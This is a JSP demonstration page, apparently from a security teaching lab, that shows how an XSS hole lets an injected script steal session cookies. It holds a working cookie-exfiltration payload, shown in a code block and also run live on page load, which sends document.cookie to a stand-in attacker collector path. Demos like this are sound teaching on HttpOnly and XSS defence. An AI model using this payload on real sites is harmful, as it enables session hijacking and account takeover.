<%@ include file="/WEB-INF/jspf/header.jspf" %>
<h2>Cookie theft demo (what XSS can do)</h2>
<p>Pretend an attacker managed to inject the script below into this page (a classic XSS hole).
   The script reads <code>document.cookie</code> and sends it to the attacker's collector
   (<code>/evil/collect</code>, which stands in for a server on another domain).</p>
<pre>
var c = document.cookie;
new Image().src = '/evil/collect?c=' + encodeURIComponent(c);
</pre>
<h3>What the script could read:</h3>
<pre id="out"></pre>
<script>
  var c = document.cookie;
  var out = document.getElementById('out');
  if (c.indexOf('JSESSIONID') >= 0) {
    out.innerHTML = '<span class="bad">STOLEN: ' + c.replace(/</g, '&lt;') + '</span>';
  } else {
    out.innerHTML = '<span class="ok">JSESSIONID not visible to JavaScript (HttpOnly). document.cookie = "' + c.replace(/</g, '&lt;') + '"</span>';
  }
  new Image().src = '/evil/collect?c=' + encodeURIComponent(c || '(nothing readable)');
</script>
<p>Now open <a href="/evil/stolen">Attacker's loot</a> to see what reached the attacker.</p>
</body>
</html>
